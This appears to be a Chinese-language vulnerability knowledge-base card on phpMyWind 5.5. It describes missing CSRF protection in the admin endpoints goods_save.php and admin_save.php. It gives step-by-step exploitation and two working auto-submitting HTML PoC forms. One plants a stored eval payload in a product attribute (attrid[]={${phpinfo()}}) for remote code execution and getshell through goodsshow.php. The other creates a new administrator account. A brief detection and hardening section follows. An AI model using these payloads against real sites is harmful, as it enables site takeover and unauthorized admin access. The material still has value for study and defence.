---
id: web-generic-csrf-phpmywind-goods-save-admin-save-no-token
title: phpMyWind 5.5 后台 goods_save.php / admin_save.php 无 CSRF 防护：Burp 生成自动提交表单借管理员会话写商品属性（attrid[]={${phpinfo()}}）→ 前台 goodsshow.php 触发存储型 eval getshell；同法可添加管理员
type: scenario
domain: web
path: web/generic/csrf
technique: phpmywind-goods-save-admin-save-csrf
tags:
- php
- cms
- phpmywind
- csrf
- backend
- rce
- eval
- admin
affected_versions: phpMyWind 5.5
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1380
  verified_at: '2026-12-18T22:02:03+08:00'
  notes: 已对照原文核对：goods_save.php/admin_save.php 无 CSRF token、Burp 生成 CSRF PoC（history.pushState、自动 submit、attrid[]=1|{ ${phpinfo()} }）、'发送给管理员…直接在前台拿到 shell'、admin_save.php 添加管理员 PoC 字段均与原文一致；卡内 PoC 为原文表单的缩减版（标 TARGET），合理；affected_versions=phpMyWind 5.5 取自原文标题；无 CVE。
url: /docs/web/generic/csrf/web-generic-csrf-phpmywind-goods-save-admin-save-no-token/
draft: false
kb_aliases:
- phpMyWind CSRF
- phpMyWind goods_save CSRF
- phpMyWind admin_save CSRF
- phpMyWind CSRF getshell
- Burp Generate CSRF PoC
- 后台无 CSRF Token 添加商品
- CSRF 添加管理员
---

## 一句话结论

phpMyWind 5.5 的后台 `admin/goods_save.php`（商品保存）与 `admin/admin_save.php`（管理员保存）等表单接口没有任何 CSRF Token / 来源校验，所有字段都可被跨站表单控制。攻击者用 Burp 生成自动提交的 HTML 表单发给已登录管理员，管理员打开后即以管理员会话新增一条带 `attrid[]=1|{${phpinfo()}}` 的商品，随后访问前台 `goodsshow.php` 触发存储型 eval 代码执行；同样手法也可以直接 POST `admin_save.php` 添加一个新管理员。

## 原理

- **无 CSRF 防护**：后台写操作只依赖登录 Cookie。原文抓包确认提交的字段“并没有进行 csrf 防护”。
- **借管理员会话写商品属性 → 存储型 eval**：`admin/goods_save.php` 接收整张商品表单（classid/typeid/brandid/title/.../attrid[]/attrvalue[]/action=add&cid=），把 `attrid[]`/`attrvalue[]` 拼进 `attrstr` 字段入库；前台 `goodsshow.php`、后台 `goods_update.php` 调 `String2Array($row['attrstr'])` 对该字段 `eval`。填 `attrid[]=1|{${phpinfo()}}`、`attrvalue[]=1`，eval 时双引号字符串里的 `${phpinfo()}` 复杂语法被执行 → 存储型 RCE（触发细节见关联卡 `web-php-rce-phpmywind-string2array-attrstr-eval-attrid`）。
- **为什么浏览器会带上会话**：跨站表单提交属于浏览器发起的普通 POST，会自动附带目标站的 Cookie（前提：Cookie 未设置 `SameSite=Lax/Strict`，或旧浏览器/同站部署）。服务端只看 Cookie，无法区分是否管理员本人操作。
- **另一条同源手法**：`admin/admin_save.php` 提交 `username/password/repassword/question/answer/nickname/levelname/checkadmin/action=add` 即可新增管理员（原文另给了 CSRF PoC，但认为“能直接 getshell 就没必要多此一举”）。
- **原文 PoC 形态**：Burp 的 Generate CSRF PoC 生成的 HTML 表单，带 `<script>document.getElementById("test").submit();</script>` 自动提交（有的版本用 `setTimeout`）。管理员在登录状态下打开该 HTML 即被“代提交”。

## 触发条件

- 目标 phpMyWind 5.5 后台；管理员已登录且会话 Cookie 有效。
- 管理员浏览器允许跨站 POST 携带 Cookie（无 SameSite 或旧浏览器/同站部署）。
- 攻击者能把 HTML 发给管理员或诱导其访问（钓鱼链接、论坛、客服）。
- （eval 路线）前台 `goodsshow.php` 可公开访问，供攻击者触发。

## 利用步骤

1. 后台正常保存一件商品，用 Burp 抓 `POST /phpmywind_5.5/admin/goods_save.php` 的请求。
2. Burp → Engagement tools → Generate CSRF PoC 生成 HTML 表单（或手写），让 `attrvalue[]=1` 与 `attrid[]=1|{${phpinfo()}}` 成对出现，其余商品字段填正常值，`action=add`。
3. 把 HTML 发给管理员；其浏览器打开后自动 submit（原文生成的表单自带 submit 脚本）。
4. 商品入库后，攻击者访问前台 `goodsshow.php?id=<新商品 id>` → `String2Array($row['attrstr'])` → eval → getshell（原文称“直接在前台拿到 shell”）。
5. 备选：用同样方式跨站 POST `admin/admin_save.php` 添加管理员（原文另附 PoC，未采用）。

## PoC

```html
<html>
  <body>
    <script>history.pushState('', '', '/')</script>
    <form action="http://TARGET/phpmywind_5.5/admin/goods_save.php" method="POST" id="test">
      <input type="hidden" name="classid" value="12" />
      <input type="hidden" name="typeid" value="10" />
      <input type="hidden" name="brandid" value="-1" />
      <input type="hidden" name="title" value="test" />
      <input type="hidden" name="attrvalue[]" value="1" />
      <input type="hidden" name="attrid[]" value="1|{${phpinfo()}}" />
      <input type="hidden" name="attrvalue[]" value="1" />
      <input type="hidden" name="attrid[]" value="2" />
      <input type="hidden" name="goodsid" value="121" />
      <input type="hidden" name="weight" value="1" />
      <input type="hidden" name="integral" value="0" />
      <input type="hidden" name="action" value="add" />
      <input type="hidden" name="cid" value="" />
    </form>
    <script>document.getElementById("test").submit();</script>
  </body>
</html>
```

添加管理员的 CSRF 表单（原文）：

```html
<form action="http://TARGET/phpmywind_5.5/admin/admin_save.php" method="POST">
  <input type="hidden" name="username" value="newadmin" />
  <input type="hidden" name="password" value="newadmin" />
  <input type="hidden" name="repassword" value="newadmin" />
  <input type="hidden" name="question" value="0" />
  <input type="hidden" name="levelname" value="1" />
  <input type="hidden" name="checkadmin" value="true" />
  <input type="hidden" name="action" value="add" />
</form>
```

## 变体与关联

- 同源存储型 eval 触发链：`web-php-rce-phpmywind-string2array-attrstr-eval-attrid`。
- 同类后台无 token CSRF 写 webshell：`web-generic-csrf-dedecms-file-manager-write-webshell`、`web-generic-csrf-hadsky-filesmanager-file-write-webshell`、`web-generic-csrf-ofcms-template-save-arbitrary-file-write`。
- CSRF 添加管理员同类：`web-generic-csrf-xyhcms-auth-adduser-no-token-admin-create`、`web-generic-csrf-bagecms-admin-create-no-token-add-super-admin`。
- 通用判定：`web-generic-csrf-missing-token-state-changing-endpoint`。
- 边界：现代浏览器默认 `SameSite=Lax` 时跨站 POST 不带 Cookie，需要旧浏览器/同站/绕过（见 csrf 目录相关卡）。

## 检测与防御

- 修复：后台所有写操作加 CSRF token（与会话绑定）并校验 Origin/Referer；会话 Cookie 设 `SameSite=Lax/Strict`。
- 检测：缺失 token 或跨站 Referer 的后台 POST；请求中 `attrid[]` 含 `{${` 等代码特征；后台商品表出现异常记录。
- 加固：敏感操作二次确认；后台限制来源 IP。
